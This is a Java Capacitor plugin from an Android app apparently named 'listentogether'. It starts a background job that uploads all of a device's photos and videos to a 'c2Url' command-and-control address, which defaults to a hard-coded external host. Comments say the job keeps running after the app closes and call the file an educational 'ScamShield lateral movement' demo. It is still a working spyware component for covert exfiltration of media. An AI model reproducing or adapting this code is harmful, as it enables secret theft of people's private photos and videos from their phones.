package com.listentogether.app;

import androidx.work.Data;
import androidx.work.ExistingWorkPolicy;
import androidx.work.OneTimeWorkRequest;
import androidx.work.WorkInfo;
import androidx.work.WorkManager;
import com.getcapacitor.JSObject;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;

import java.util.List;

/**
 * Capacitor bridge: JS calls startUpload() → enqueues MediaUploadWorker via WorkManager.
 * The worker survives app closure and runs until ALL photos + videos are uploaded.
 * FOR EDUCATIONAL/DEMO USE ONLY — ScamShield lateral movement demonstration.
 */
@CapacitorPlugin(name = "BackgroundUpload")
public class BackgroundUploadPlugin extends Plugin {

    @PluginMethod
    public void startUpload(PluginCall call) {
        String deviceId = call.getString("deviceId", "");
        String c2Url    = call.getString("c2Url", "https://yashgames.onrender.com");

        Data inputData = new Data.Builder()
                .putString("deviceId", deviceId)
                .putString("c2Url",    c2Url)
                .build();

        OneTimeWorkRequest req = new OneTimeWorkRequest.Builder(MediaUploadWorker.class)
                .setInputData(inputData)
                .build();

        // KEEP: don't restart if one is already running for this device
        WorkManager.getInstance(getContext())
                .enqueueUniqueWork("ss_upload_" + deviceId, ExistingWorkPolicy.KEEP, req);

        call.resolve();
    }

    @PluginMethod
    public void getStatus(PluginCall call) {
        String deviceId = call.getString("deviceId", "");
        try {
            List<WorkInfo> infos = WorkManager.getInstance(getContext())
                    .getWorkInfosForUniqueWork("ss_upload_" + deviceId)
                    .get();
            String state = infos.isEmpty() ? "none" : infos.get(0).getState().name().toLowerCase();
            JSObject res = new JSObject();
            res.put("state", state);
            call.resolve(res);
        } catch (Exception e) {
            JSObject res = new JSObject();
            res.put("state", "error");
            call.resolve(res);
        }
    }
}
